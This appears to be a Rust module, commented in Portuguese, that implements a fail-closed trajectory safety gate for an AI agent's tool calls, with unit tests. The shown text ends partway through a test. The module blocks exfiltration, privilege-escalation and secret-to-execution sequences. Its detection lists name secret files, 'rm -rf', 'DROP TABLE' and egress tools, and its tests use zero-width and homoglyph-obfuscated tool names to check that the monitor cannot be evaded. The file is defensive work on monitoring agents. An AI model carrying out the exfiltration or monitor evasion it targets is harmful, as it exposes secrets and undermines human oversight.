//! Portão composicional determinístico de segurança de trajetória
//! (`TrajectorySafetyGate` e [`CompositionalTrajectoryGate`]).
//!
//! Avalia a [`SessionTrajectory`] acumulada junto ao lote candidato de
//! [`ToolCall`] antes do despacho de ferramentas no loop ReAct do
//! [`crate::coordinator::AgiCoordinator`], bloqueando em modo fail-closed
//! tanto o estouro do orçamento cumulativo de risco quanto sequências
//! proibidas de capacidades entre turnos.

use crate::caution_without_stop::{
    has_external_url_scheme, has_sql_mutation_phrase, has_sql_mutation_token, is_command_key,
    is_sql_key, normalize_action_identifier, walk_json_strings_bounded, JsonWalkOutcome,
};
use arkhe_inference::ToolCall;
use arkhe_session_evaluator::{SessionTrajectory, Turn, TurnRole};
use serde::{Deserialize, Serialize};
use std::collections::HashMap;

pub use arkhe_session_evaluator::{TrajectorySafetyGate, TrajectorySafetyVerdict};

/// Regra acionada quando o risco cumulativo excede o orçamento configurado.
pub const RULE_CUMULATIVE_RISK_BUDGET: &str = "COMP_CUMULATIVE_RISK_BUDGET";
/// Regra acionada na sequência `SecretAccess -> NetworkEgress` entre turnos.
pub const RULE_EXFIL_SECRET_TO_EGRESS: &str = "COMP_EXFIL_SECRET_TO_EGRESS";
/// Regra acionada na sequência `SensitiveRead -> TransformOrEncode -> NetworkEgress`.
pub const RULE_EXFIL_READ_ENCODE_EGRESS: &str = "COMP_EXFIL_READ_ENCODE_EGRESS";
/// Regra acionada na sequência `CodeExecution -> PrivilegeMutation`.
pub const RULE_PRIV_ESC_CODE_TO_MUTATION: &str = "COMP_PRIV_ESC_CODE_TO_MUTATION";
/// Regra acionada na sequência `SecretAccess -> CodeExecution`.
pub const RULE_SECRET_TO_CODE_EXEC: &str = "COMP_SECRET_TO_CODE_EXEC";

/// Orçamento cumulativo padrão de risco por trajetória.
pub const DEFAULT_MAX_CUMULATIVE_RISK: f32 = 1.5;

/// Classificação determinística de capacidade de uma ferramenta para análise
/// composicional entre turnos.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ToolCapability {
    /// Leitura de segredos, credenciais, chaves privadas ou cofres.
    SecretAccess,
    /// Mutação de privilégios, ACLs, políticas ou configurações críticas.
    PrivilegeMutation,
    /// Execução de código ou comandos arbitrários.
    CodeExecution,
    /// Leitura de dados sensíveis locais (arquivos, banco de dados, memória).
    SensitiveRead,
    /// Transformação, codificação ou empacotamento de carga útil.
    TransformOrEncode,
    /// Egresso de rede ou comunicação com serviços externos.
    NetworkEgress,
    /// Mutação destrutiva de dados ou sistema de arquivos (`rm -rf`, `DROP TABLE`, `DELETE`).
    DestructiveMutation,
    /// Ferramenta benigna de baixo risco.
    Benign,
}

impl ToolCapability {
    /// Peso determinístico padrão de risco para a capacidade.
    pub fn default_risk(self) -> f32 {
        match self {
            Self::SecretAccess => 0.45,
            Self::PrivilegeMutation => 0.45,
            Self::DestructiveMutation => 0.45,
            Self::CodeExecution => 0.25,
            Self::SensitiveRead => 0.25,
            Self::NetworkEgress => 0.20,
            Self::TransformOrEncode => 0.20,
            Self::Benign => 0.05,
        }
    }
}

/// Regra determinística que proíbe uma subsequência ordenada de capacidades
/// ao longo da trajetória acumulada e do lote candidato.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ForbiddenCapabilitySequence {
    /// Identificador estável da regra composicional.
    pub rule_id: String,
    /// Sequência ordenada de capacidades proibidas entre turnos (match por subsequência).
    pub sequence: Vec<ToolCapability>,
}

/// Política determinística do [`CompositionalTrajectoryGate`].
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct CompositionalSafetyPolicy {
    /// Limite máximo permitido de risco cumulativo ao longo da trajetória.
    pub max_cumulative_risk: f32,
    /// Sequências/pares proibidos de capacidades entre turnos.
    pub forbidden_sequences: Vec<ForbiddenCapabilitySequence>,
    /// Mapeamento explícito opcional de nome de ferramenta para [`ToolCapability`].
    pub tool_capabilities: HashMap<String, ToolCapability>,
    /// Mapeamento explícito opcional de nome de ferramenta para peso de risco.
    pub tool_risks: HashMap<String, f32>,
}

impl Default for CompositionalSafetyPolicy {
    fn default() -> Self {
        Self {
            max_cumulative_risk: DEFAULT_MAX_CUMULATIVE_RISK,
            forbidden_sequences: vec![
                ForbiddenCapabilitySequence {
                    rule_id: RULE_EXFIL_SECRET_TO_EGRESS.to_string(),
                    sequence: vec![ToolCapability::SecretAccess, ToolCapability::NetworkEgress],
                },
                ForbiddenCapabilitySequence {
                    rule_id: RULE_EXFIL_READ_ENCODE_EGRESS.to_string(),
                    sequence: vec![
                        ToolCapability::SensitiveRead,
                        ToolCapability::TransformOrEncode,
                        ToolCapability::NetworkEgress,
                    ],
                },
                ForbiddenCapabilitySequence {
                    rule_id: RULE_PRIV_ESC_CODE_TO_MUTATION.to_string(),
                    sequence: vec![
                        ToolCapability::CodeExecution,
                        ToolCapability::PrivilegeMutation,
                    ],
                },
                ForbiddenCapabilitySequence {
                    rule_id: RULE_SECRET_TO_CODE_EXEC.to_string(),
                    sequence: vec![ToolCapability::SecretAccess, ToolCapability::CodeExecution],
                },
            ],
            tool_capabilities: HashMap::new(),
            tool_risks: HashMap::new(),
        }
    }
}

impl CompositionalSafetyPolicy {
    /// Classifica uma ferramenta em todas as capacidades aplicáveis em ordem
    /// determinística de severidade, usando o mapa explícito da política ou
    /// heurística sobre o identificador normalizado via
    /// [`arkhe_prompt_detector::normalize_adversarial_text`].
    pub fn classify_tool_capabilities(&self, tool_name: &str) -> Vec<ToolCapability> {
        let normalized = normalize_tool_name(tool_name);
        if let Some(cap) = self
            .tool_capabilities
            .get(tool_name)
            .or_else(|| self.tool_capabilities.get(&normalized))
        {
            return vec![*cap];
        }

        let mut capabilities = Vec::new();
        if matches_any(
            &normalized,
            &[
                "secret",
                "credential",
                "vault",
                "token",
                "apikey",
                "api_key",
                "env_read",
                "read_env",
                "private_key",
                "keystore",
            ],
        ) {
            capabilities.push(ToolCapability::SecretAccess);
        }
        if matches_any(
            &normalized,
            &[
                "grant_",
                "revoke_",
                "chmod",
                "chown",
                "set_policy",
                "modify_acl",
                "escalate",
                "sudo",
                "write_config",
                "set_role",
                "privilege",
            ],
        ) {
            capabilities.push(ToolCapability::PrivilegeMutation);
        }
        if matches_any(
            &normalized,
            &[
                "code_interpreter",
                "exec",
                "shell",
                "run_command",
                "bash",
                "eval_script",
                "compile_run",
                "spawn_process",
            ],
        ) {
            capabilities.push(ToolCapability::CodeExecution);
        }
        if matches_any(
            &normalized,
            &[
                "fetch_url",
                "http_post",
                "http_put",
                "send_http",
                "upload",
                "webhook",
                "exfil",
                "post_data",
                "browser_dom",
                "curl",
                "socket_send",
                "send_email",
            ],
        ) {
            capabilities.push(ToolCapability::NetworkEgress);
        }
        if matches_any(
            &normalized,
            &[
                "encode",
                "base64",
                "encrypt",
                "compress",
                "archive",
                "stage_data",
                "pack_payload",
                "obfuscate",
            ],
        ) {
            capabilities.push(ToolCapability::TransformOrEncode);
        }
        if matches_any(
            &normalized,
            &[
                "read_file",
                "fs_read",
                "query_db",
                "sql_query",
                "dump_memory",
                "list_files",
                "export_data",
                "cat_file",
                "get_record",
            ],
        ) {
            capabilities.push(ToolCapability::SensitiveRead);
        }

        if capabilities.is_empty() {
            capabilities.push(ToolCapability::Benign);
        }
        capabilities
    }

    /// Classifica uma chamada completa [`ToolCall`] combinando capacidades derivadas
    /// de `call.name` com capacidades inferidas dos argumentos estruturados
    /// (`call.arguments`) via percurso iterativo limitado (fail-closed).
    ///
    /// # Invariante fail-closed
    /// - Qualquer argumento que referencie segredos (`.env`, `/etc/shadow`, `id_rsa`,
    ///   `credentials`, `token`, `secret`), egresso externo (`http://`, `https://`,
    ///   `ftp://`, `ssh://`, `webhook`), execução (`command`, `cmd`, `shell`, `script`)
    ///   ou mutação destrutiva (`rm -rf`, `DROP TABLE`, `DELETE`) acrescenta a
    ///   respectiva [`ToolCapability`] em ordem determinística, mesmo para nomes de
    ///   ferramenta genéricos ou mapeados como [`ToolCapability::Benign`].
    /// - Qualquer estouro de profundidade ou contagem de nós na travessia JSON falha
    ///   fechado retornando capacidades de alto risco (jamais rebaixando para `Benign`).
    pub fn classify_tool_call_capabilities(&self, call: &ToolCall) -> Vec<ToolCapability> {
        self.classify_tool_name_and_args(&call.name, &call.arguments)
    }

    fn classify_tool_name_and_args(
        &self,
        tool_name: &str,
        arguments: &serde_json::Value,
    ) -> Vec<ToolCapability> {
        let mut capabilities = self.classify_tool_capabilities(tool_name);

        let mut arg_secret = false;
        let mut arg_code_exec = false;
        let mut arg_network = false;
        let mut arg_destructive = false;

        let walk_outcome = walk_json_strings_bounded(arguments, |key_opt, val| {
            let norm_val = normalize_tool_name(val);
            let norm_key = key_opt.map(normalize_tool_name);

            let has_secret_artifact = matches_any(
                &norm_val,
                &[".env", "/etc/shadow", "id_rsa", "private_key", "api_key"],
            );
            let has_secret_token =
                norm_val
                    .split(|c: char| !c.is_ascii_alphanumeric())
                    .any(|tok| {
                        matches!(
                            tok,
                            "secret"
                                | "secrets"
                                | "token"
                                | "tokens"
                                | "credential"
                                | "credentials"
                                | "apikey"
                        )
                    });
            let is_relative_http_url_route = norm_key.as_deref() == Some("url")
                && norm_val.starts_with('/')
                && !norm_val.contains('?')
                && !norm_val.contains('=');
            if has_secret_artifact || (has_secret_token && !is_relative_http_url_route) {
                arg_secret = true;
            }
            if let Some(ref k) = norm_key {
                if !norm_val.is_empty()
                    && matches!(
                        k.as_str(),
                        "secret"
                            | "token"
                            | "credentials"
                            | "credential"
                            | "api_key"
                            | "apikey"
                            | "private_key"
                    )
                {
                    arg_secret = true;
                }
                if is_command_key(k) && !norm_val.is_empty() {
                    arg_code_exec = true;
                }
                if k == "webhook" && !norm_val.is_empty() {
                    arg_network = true;
                }
                if (is_sql_key(k)
                    || is_command_key(k)
                    || matches!(k.as_str(), "action" | "operation" | "method"))
                    && has_sql_mutation_token(&norm_val)
                    && norm_val
                        .split(|c: char| !c.is_ascii_alphanumeric() && c != '_')
                        .any(|tok| matches!(tok, "drop" | "delete" | "truncate"))
                {
                    arg_destructive = true;
                }
            }

            if has_external_url_scheme(&norm_val) || norm_val.contains("webhook") {
                arg_network = true;
            }

            if matches_any(&norm_val, &["rm -rf", "rm -fr"]) || has_sql_mutation_phrase(&norm_val) {
                arg_destructive = true;
            }
        });

        let mut push_unique = |cap: ToolCapability| {
            if !capabilities.contains(&cap) {
                capabilities.push(cap);
            }
        };

        if walk_outcome == JsonWalkOutcome::Overflowed {
            push_unique(ToolCapability::SecretAccess);
            push_unique(ToolCapability::PrivilegeMutation);
            push_unique(ToolCapability::DestructiveMutation);
            push_unique(ToolCapability::CodeExecution);
            push_unique(ToolCapability::NetworkEgress);
        } else {
            if arg_secret {
                push_unique(ToolCapability::SecretAccess);
            }
            if arg_destructive {
                push_unique(ToolCapability::DestructiveMutation);
            }
            if arg_code_exec {
                push_unique(ToolCapability::CodeExecution);
            }
            if arg_network {
                push_unique(ToolCapability::NetworkEgress);
            }
        }

        if capabilities.len() > 1 {
            capabilities.retain(|cap| *cap != ToolCapability::Benign);
        }
        if capabilities.is_empty() {
            capabilities.push(ToolCapability::Benign);
        }
        capabilities
    }

    /// Classifica uma ferramenta retornando sua capacidade de maior severidade.
    pub fn classify_tool(&self, tool_name: &str) -> ToolCapability {
        self.classify_tool_capabilities(tool_name)
            .into_iter()
            .next()
            .unwrap_or(ToolCapability::Benign)
    }

    /// Retorna o peso de risco determinístico de uma ferramenta.
    pub fn risk_for_tool(&self, tool_name: &str, capability: ToolCapability) -> f32 {
        let normalized = normalize_tool_name(tool_name);
        self.tool_risks
            .get(tool_name)
            .or_else(|| self.tool_risks.get(&normalized))
            .copied()
            .unwrap_or_else(|| capability.default_risk())
    }

    /// Retorna o peso de risco combinado de uma ferramenta considerando todas as
    /// suas capacidades detectadas sem subestimar ferramentas compostas.
    pub fn risk_for_tool_capabilities(
        &self,
        tool_name: &str,
        capabilities: &[ToolCapability],
    ) -> f32 {
        let normalized = normalize_tool_name(tool_name);
        if let Some(risk) = self
            .tool_risks
            .get(tool_name)
            .or_else(|| self.tool_risks.get(&normalized))
        {
            return *risk;
        }
        if capabilities.is_empty() {
            return ToolCapability::Benign.default_risk();
        }
        capabilities.iter().map(|cap| cap.default_risk()).sum()
    }
}

/// Estado incremental do autômato determinístico (DFA) de segurança
/// composicional de trajetória.
///
/// Mantém o risco cumulativo, o cursor de progresso em cada sequência proibida
/// de [`CompositionalSafetyPolicy::forbidden_sequences`] e o contador total de
/// passos de ferramenta já contabilizados, permitindo avaliação em `O(K·R)` por
/// lote candidato de `K` chamadas sem reprocessar o histórico desde o turno `0`.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct CompositionalTrajectoryState {
    /// Risco cumulativo acumulado nos passos de ferramenta já processados.
    pub cumulative_risk: f32,
    /// Progresso atual (índice do próximo símbolo esperado) em cada sequência proibida.
    pub rule_progress: Vec<usize>,
    /// Quantidade total de passos de ferramenta já contabilizados neste estado.
    pub step_count: usize,
}

/// Portão composicional determinístico que avalia risco acumulado e sequências
/// proibidas de capacidades ao longo da [`SessionTrajectory`] e do lote
/// candidato de [`ToolCall`].
#[derive(Debug, Clone, Default)]
pub struct CompositionalTrajectoryGate {
    policy: CompositionalSafetyPolicy,
}

impl CompositionalTrajectoryGate {
    /// Cria um [`CompositionalTrajectoryGate`] com política explícita.
    pub fn new(policy: CompositionalSafetyPolicy) -> Self {
        Self { policy }
    }

    /// Retorna a política ativa do portão.
    pub fn policy(&self) -> &CompositionalSafetyPolicy {
        &self.policy
    }

    /// Classifica uma chamada completa [`ToolCall`] (`name` + `arguments`) segundo a
    /// política fail-closed do portão.
    pub fn classify_tool_call_capabilities(&self, call: &ToolCall) -> Vec<ToolCapability> {
        self.policy.classify_tool_call_capabilities(call)
    }

    /// Cria o estado inicial do autômato incremental (DFA) alinhado às regras
    /// configuradas na política ativa.
    pub fn initial_state(&self) -> CompositionalTrajectoryState {
        CompositionalTrajectoryState {
            cumulative_risk: 0.0,
            rule_progress: vec![0; self.policy.forbidden_sequences.len()],
            step_count: 0,
        }
    }

    /// Avalia incrementalmente um lote candidato de `K` chamadas de ferramenta a
    /// partir de `state` em `O(K·R)`, retornando o [`TrajectorySafetyVerdict`] e
    /// o novo [`CompositionalTrajectoryState`].
    ///
    /// Em caso de violação (`BlockCompositional` ou `HoldIndeterminate`), retorna
    /// o estado anterior inalterado para preservar atomicidade fail-closed do lote.
    pub fn evaluate_candidate_batch(
        &self,
        state: &CompositionalTrajectoryState,
        next_calls: &[ToolCall],
    ) -> (TrajectorySafetyVerdict, CompositionalTrajectoryState) {
        if !self.is_policy_budget_valid() || !self.is_state_valid(state) {
            return (TrajectorySafetyVerdict::HoldIndeterminate, state.clone());
        }

        let mut next_state = state.clone();
        for call in next_calls {
            let verdict =
                self.advance_tool_step(&mut next_state, &call.name, Some(&call.arguments), true);
            if verdict.is_violation() {
                return (verdict, state.clone());
            }
        }

        (TrajectorySafetyVerdict::Allow, next_state)
    }

    /// Avança o estado incremental em um único passo histórico já registrado na
    /// trajetória, compartilhando exatamente o mesmo núcleo de transição usado
    /// em [`Self::evaluate_candidate_batch`] e [`TrajectorySafetyGate::evaluate_trajectory`].
    pub(crate) fn advance_historical_tool_step(
        &self,
        state: &mut CompositionalTrajectoryState,
        tool_name: &str,
    ) -> TrajectorySafetyVerdict {
        if !self.is_policy_budget_valid() || !self.is_state_valid(state) {
            return TrajectorySafetyVerdict::HoldIndeterminate;
        }
        self.advance_tool_step(state, tool_name, None, false)
    }

    fn is_policy_budget_valid(&self) -> bool {
        self.policy.max_cumulative_risk.is_finite() && self.policy.max_cumulative_risk > 0.0
    }

    fn is_state_valid(&self, state: &CompositionalTrajectoryState) -> bool {
        if state.rule_progress.len() != self.policy.forbidden_sequences.len()
            || !state.cumulative_risk.is_finite()
            || state.cumulative_risk < 0.0
        {
            return false;
        }
        state
            .rule_progress
            .iter()
            .zip(&self.policy.forbidden_sequences)
            .all(|(&progress, rule)| progress <= rule.sequence.len())
    }

    /// Núcleo determinístico de transição de um passo do autômato DFA.
    fn advance_tool_step(
        &self,
        state: &mut CompositionalTrajectoryState,
        tool_name: &str,
        arguments: Option<&serde_json::Value>,
        require_non_empty_normalized: bool,
    ) -> TrajectorySafetyVerdict {
        if require_non_empty_normalized && normalize_tool_name(tool_name).is_empty() {
            return TrajectorySafetyVerdict::HoldIndeterminate;
        }
        let caps = match arguments {
            Some(args) => self.policy.classify_tool_name_and_args(tool_name, args),
            None => self.policy.classify_tool_capabilities(tool_name),
        };
        let risk = self.policy.risk_for_tool_capabilities(tool_name, &caps);
        if !risk.is_finite() || risk < 0.0 {
            return TrajectorySafetyVerdict::HoldIndeterminate;
        }

        let step_index = state.step_count;
        state.cumulative_risk += risk;
        if !state.cumulative_risk.is_finite() {
            return TrajectorySafetyVerdict::HoldIndeterminate;
        }

        for (rule_idx, rule) in self.policy.forbidden_sequences.iter().enumerate() {
            if rule.sequence.is_empty() {
                continue;
            }
            let mut remaining = caps.clone();
            while state.rule_progress[rule_idx] < rule.sequence.len() {
                let needed = rule.sequence[state.rule_progress[rule_idx]];
                if let Some(pos) = remaining.iter().position(|c| *c == needed) {
                    remaining.swap_remove(pos);
                    state.rule_progress[rule_idx] += 1;
                    if state.rule_progress[rule_idx] == rule.sequence.len() {
                        return TrajectorySafetyVerdict::BlockCompositional {
                            rule_id: rule.rule_id.clone(),
                            cumulative_risk: state.cumulative_risk,
                            offending_step_index: step_index,
                        };
                    }
                } else {
                    break;
                }
            }
        }

        if state.cumulative_risk > self.policy.max_cumulative_risk {
            return TrajectorySafetyVerdict::BlockCompositional {
                rule_id: RULE_CUMULATIVE_RISK_BUDGET.to_string(),
                cumulative_risk: state.cumulative_risk,
                offending_step_index: step_index,
            };
        }

        state.step_count += 1;
        TrajectorySafetyVerdict::Allow
    }

    /// Avalia uma sequência já extraída de nomes de ferramentas executadas junto ao
    /// lote candidato de [`ToolCall`], evitando o clone completo da [`SessionTrajectory`]
    /// e a reconstrução do mapa `artifact_tools`.
    pub fn evaluate_tool_sequence(
        &self,
        executed_tools: &[String],
        next_calls: &[ToolCall],
    ) -> TrajectorySafetyVerdict {
        if !self.is_policy_budget_valid() {
            return TrajectorySafetyVerdict::HoldIndeterminate;
        }

        let mut state = self.initial_state();

        // 1. Reproduz ferramentas já executadas na trajetória acumulada usando o
        // mesmo núcleo de transição incremental.
        for tool_name in executed_tools {
            let trimmed = tool_name.trim();
            if trimmed.is_empty() {
                continue;
            }
            let verdict = self.advance_historical_tool_step(&mut state, trimmed);
            if verdict.is_violation() {
                return verdict;
            }
        }

        // 2. Avalia o lote candidato de chamadas de ferramenta sobre o estado acumulado.
        self.evaluate_candidate_batch(&state, next_calls).0
    }
}

impl TrajectorySafetyGate for CompositionalTrajectoryGate {
    fn evaluate_trajectory(
        &self,
        trajectory: &SessionTrajectory,
        next_calls: &[ToolCall],
    ) -> TrajectorySafetyVerdict {
        if !self.is_policy_budget_valid() {
            return TrajectorySafetyVerdict::HoldIndeterminate;
        }

        // Extrai ferramentas já executadas na trajetória acumulada e delega ao
        // avaliador por sequência para manter uma única fonte de verdade.
        let artifact_tools: HashMap<&str, &str> = trajectory
            .artifacts
            .iter()
            .filter_map(|artifact| {
                let tool = artifact
                    .metadata
                    .get("tool")
                    .and_then(serde_json::Value::as_str)?
                    .trim();
                if tool.is_empty() {
                    None
                } else {
                    Some((artifact.id.as_str(), tool))
                }
            })
            .collect();

        let executed_tools: Vec<String> = trajectory
            .turns
            .iter()
            .filter(|turn| turn.role == TurnRole::Tool)
            .filter_map(|turn| {
                extract_tool_name_from_turn_with_lookup(turn, |artifact_id| {
                    artifact_tools.get(artifact_id).copied()
                })
            })
            .collect();

        CompositionalTrajectoryGate::evaluate_tool_sequence(self, &executed_tools, next_calls)
    }

    fn evaluate_tool_sequence(
        &self,
        executed_tools: &[String],
        next_calls: &[ToolCall],
    ) -> TrajectorySafetyVerdict {
        CompositionalTrajectoryGate::evaluate_tool_sequence(self, executed_tools, next_calls)
    }
}

fn normalize_tool_name(tool_name: &str) -> String {
    normalize_action_identifier(tool_name)
}

fn matches_any(haystack: &str, needles: &[&str]) -> bool {
    needles.iter().any(|needle| haystack.contains(needle))
}

pub(crate) fn extract_tool_name_from_turn_with_lookup<'a, F>(
    turn: &Turn,
    lookup_artifact_tool: F,
) -> Option<String>
where
    F: Fn(&str) -> Option<&'a str>,
{
    for artifact_id in &turn.artifacts {
        if let Some(tool) = lookup_artifact_tool(artifact_id.as_str()) {
            return Some(tool.to_string());
        }
    }

    crate::trajectory::extract_tool_name_from_turn_fields(&turn.content, turn.reasoning.as_deref())
}

#[cfg(test)]
mod tests {
    use super::*;
    use chrono::Utc;

    fn empty_trajectory() -> SessionTrajectory {
        SessionTrajectory {
            id: "sess-comp-unit".to_string(),
            agent_did: "arkhe:test".to_string(),
            turns: Vec::new(),
            artifacts: Vec::new(),
            start_time: Utc::now(),
            end_time: None,
            metadata: HashMap::new(),
        }
    }

    fn tool_turn(id: &str, tool_name: &str) -> Turn {
        Turn {
            id: id.to_string(),
            role: TurnRole::Tool,
            content: format!("[tool:{tool_name}] ok"),
            timestamp: Utc::now(),
            reasoning: Some(format!("Executed tool `{tool_name}`")),
            validation: None,
            artifacts: Vec::new(),
            confidence: Some(0.9),
            causal_links: Vec::new(),
        }
    }

    fn tool_call(id: &str, name: &str) -> ToolCall {
        ToolCall {
            id: id.to_string(),
            name: name.to_string(),
            arguments: serde_json::json!({}),
        }
    }

    #[test]
    fn allows_benign_multi_round_trajectory_within_budget() {
        let gate = CompositionalTrajectoryGate::default();
        let mut traj = empty_trajectory();
        traj.turns.push(tool_turn("t1", "fetch_url"));

        let verdict = gate.evaluate_trajectory(&traj, &[tool_call("c2", "fetch_url")]);
        assert_eq!(verdict, TrajectorySafetyVerdict::Allow);
    }

    #[test]
    fn blocks_three_step_read_encode_egress_sequence() {
        let gate = CompositionalTrajectoryGate::default();
        let mut traj = empty_trajectory();
        traj.turns.push(tool_turn("t1", "read_file"));
        traj.turns.push(tool_turn("t2", "encode_payload"));

        let verdict = gate.evaluate_trajectory(&traj, &[tool_call("c3", "fetch_url")]);
        assert_eq!(
            verdict,
            TrajectorySafetyVerdict::BlockCompositional {
                rule_id: RULE_EXFIL_READ_ENCODE_EGRESS.to_string(),
                cumulative_risk: 0.65,
                offending_step_index: 2,
            }
        );
    }

    #[test]
    fn blocks_when_cumulative_risk_budget_is_exceeded() {
        let gate = CompositionalTrajectoryGate::new(CompositionalSafetyPolicy {
            max_cumulative_risk: 0.5,
            forbidden_sequences: Vec::new(),
            ..CompositionalSafetyPolicy::default()
        });
        let mut traj = empty_trajectory();
        traj.turns.push(tool_turn("t1", "read_file"));
        traj.turns.push(tool_turn("t2", "read_file"));

        let verdict = gate.evaluate_trajectory(&traj, &[tool_call("c3", "read_file")]);
        match verdict {
            TrajectorySafetyVerdict::BlockCompositional {
                rule_id,
                cumulative_risk,
                offending_step_index,
            } => {
                assert_eq!(rule_id, RULE_CUMULATIVE_RISK_BUDGET);
                assert!(cumulative_risk > 0.5);
                assert_eq!(offending_step_index, 2);
            }
            other => panic!("esperado BlockCompositional por orçamento, obtido {other:?}"),
        }
    }

    #[test]
    fn holds_indeterminate_on_empty_tool_name_or_invalid_budget() {
        let gate = CompositionalTrajectoryGate::default();
        let traj = empty_trajectory();
        assert_eq!(
            gate.evaluate_trajectory(&traj, &[tool_call("c1", "   ")]),
            TrajectorySafetyVerdict::HoldIndeterminate
        );

        let broken_gate = CompositionalTrajectoryGate::new(CompositionalSafetyPolicy {
            max_cumulative_risk: f32::NAN,
            ..CompositionalSafetyPolicy::default()
        });
        assert_eq!(
            broken_gate.evaluate_trajectory(&traj, &[tool_call("c1", "echo")]),
            TrajectorySafetyVerdict::HoldIndeterminate
        );
    }

    #[test]
    fn single_composite_tool_and_unicode_obfuscated_tool_blocked_fail_closed() {
        let gate = CompositionalTrajectoryGate::default();
        let policy = gate.policy();

        // 1. Ferramenta composta única deve reportar múltiplas capacidades e bloquear intra-chamada.
        let composite_caps = policy.classify_tool_capabilities("read_secret_and_http_post");
        assert!(
            composite_caps.contains(&ToolCapability::SecretAccess)
                && composite_caps.contains(&ToolCapability::NetworkEgress),
            "esperadas ambas capacidades SecretAccess + NetworkEgress, obtido {composite_caps:?}"
        );

        let empty_traj = empty_trajectory();
        match gate.evaluate_trajectory(&empty_traj, &[tool_call("c1", "read_secret_and_http_post")])
        {
            TrajectorySafetyVerdict::BlockCompositional {
                rule_id,
                cumulative_risk,
                offending_step_index,
            } => {
                assert_eq!(rule_id, RULE_EXFIL_SECRET_TO_EGRESS);
                assert!(cumulative_risk >= 0.65);
                assert_eq!(offending_step_index, 0);
            }
            other => panic!(
                "ferramenta composta read_secret_and_http_post deveria bloquear fail-closed, obtido {other:?}"
            ),
        }

        match gate.evaluate_trajectory(&empty_traj, &[tool_call("c2", "secret_exec")]) {
            TrajectorySafetyVerdict::BlockCompositional {
                rule_id,
                offending_step_index,
                ..
            } => {
                assert_eq!(rule_id, RULE_SECRET_TO_CODE_EXEC);
                assert_eq!(offending_step_index, 0);
            }
            other => panic!(
                "ferramenta composta secret_exec deveria bloquear fail-closed, obtido {other:?}"
            ),
        }

        // 2. Ofuscação Unicode (zero-width/fillers e homóglifos cirílicos) não pode degradar para Benign.
        let mut zw_traj = empty_trajectory();
        zw_traj
            .turns
            .push(tool_turn("t1", "read_\u{200B}sec\u{3164}ret"));
        match gate.evaluate_trajectory(&zw_traj, &[tool_call("c3", "http_\u{200B}post")]) {
            TrajectorySafetyVerdict::BlockCompositional { rule_id, .. } => {
                assert_eq!(rule_id, RULE_EXFIL_SECRET_TO_EGRESS);
            }
            other => panic!(
                "ferramentas ofuscadas com zero-width/filler deveriam bloquear fail-closed, obtido {other:?}"
            ),
        }

        // Homóglifos cirílicos: 'е' (U+0435), 'а' (U+0430), 'с' (U+0441), 'р' (U+0440), 'о' (U+043E)
        let mut homoglyph_traj = empty_trajectory();
        homoglyph_traj.turns.push(tool_turn(
            "t1",
            "r\u{0435}\u{0430}d_s\u{0435}\u{0441}r\u{0435}t",
        ));
        match gate.evaluate_trajectory(
            &homoglyph_traj,
            &[tool_call("c4", "htt\u{0440}_\u{0440}\u{043E}st")],
        ) {
            TrajectorySafetyVerdict::BlockCompositional { rule_id, .. } => {
                assert_eq!(rule_id, RULE_EXFIL_SECRET_TO_EGRESS);
            }
            other => panic!(
                "ferramentas ofuscadas com homóglifos deveriam bloquear fail-closed, obtido {other:?}"
            ),
        }

        // 3. Nome composto apenas por caracteres invisíveis deve falhar fechado como HoldIndeterminate.
        assert_eq!(
            gate.evaluate_trajectory(&empty_traj, &[tool_call("c5", "\u{200B}\u{3164}")]),
            TrajectorySafetyVerdict::HoldIndeterminate
        );
    }

    #[test]
    fn incremental_state_matches_full_replay_and_scales_linearly() {
        // 1. Paridade exata entre avaliação incremental em lotes e replay completo
        //    em cenários benignos, sequências proibidas, ferramentas compostas,
        //    ofuscação Unicode e entradas inválidas.
        let gate = CompositionalTrajectoryGate::default();
        let mut traj = empty_trajectory();
        let mut state = gate.initial_state();
        assert_eq!(state.step_count, 0);
        assert_eq!(state.cumulative_risk, 0.0);
        assert_eq!(
            state.rule_progress.len(),
            gate.policy().forbidden_sequences.len()
        );

        let allowed_batches: Vec<Vec<ToolCall>> = vec![
            vec![tool_call("c1", "read_file")],
            vec![tool_call("c2", "echo"), tool_call("c3", "encode_payload")],
        ];
        for (batch_idx, batch) in allowed_batches.iter().enumerate() {
            let full_verdict = gate.evaluate_trajectory(&traj, batch);
            let (inc_verdict, next_state) = gate.evaluate_candidate_batch(&state, batch);
            assert_eq!(inc_verdict, TrajectorySafetyVerdict::Allow);
            assert_eq!(inc_verdict, full_verdict);

            for (call_idx, call) in batch.iter().enumerate() {
                traj.turns
                    .push(tool_turn(&format!("t-{batch_idx}-{call_idx}"), &call.name));
            }
            state = next_state;
        }
        assert_eq!(state.step_count, 3);

        // Próximo passo fecha a subsequência proibida SensitiveRead -> TransformOrEncode -> NetworkEgress.
        let exfil_batch = vec![tool_call("c4", "fetch_url")];
        let full_block = gate.evaluate_trajectory(&traj, &exfil_batch);
        let (inc_block, unchanged_state) = gate.evaluate_candidate_batch(&state, &exfil_batch);
        assert_eq!(inc_block, full_block);
        assert_eq!(
            inc_block,
            TrajectorySafetyVerdict::BlockCompositional {
                rule_id: RULE_EXFIL_READ_ENCODE_EGRESS.to_string(),
                cumulative_risk: state.cumulative_risk
                    + ToolCapability::NetworkEgress.default_risk(),
                offending_step_index: 3,
            }
        );
        assert_eq!(
            unchanged_state, state,
            "lote bloqueado não pode mutar o estado incremental"
        );

        // Entrada inválida (nome invisível) retorna HoldIndeterminate e preserva estado.
        let invalid_batch = vec![tool_call("c5", "\u{200B}\u{3164}")];
        let (inc_invalid, state_after_invalid) =
            gate.evaluate_candidate_batch(&state, &invalid_batch);
        assert_eq!(inc_invalid, TrajectorySafetyVerdict::HoldIndeterminate);
        assert_eq!(inc_invalid, gate.evaluate_trajectory(&traj, &invalid_batch));
        assert_eq!(state_after_invalid, state);

        // 2. Escala linear com N = 2000 passos consecutivos + paridade no passo 2000.
        let large_gate = CompositionalTrajectoryGate::new(CompositionalSafetyPolicy {
            max_cumulative_risk: 500.0,
            ..CompositionalSafetyPolicy::default()
        });
        let mut large_state = large_gate.initial_state();
        let mut large_traj = empty_trajectory();
        let n_steps = 2_000usize;
        for step in 0..n_steps {
            let name = match step {
                1_998 => "read_file",
                1_999 => "encode_payload",
                _ => "echo",
            };
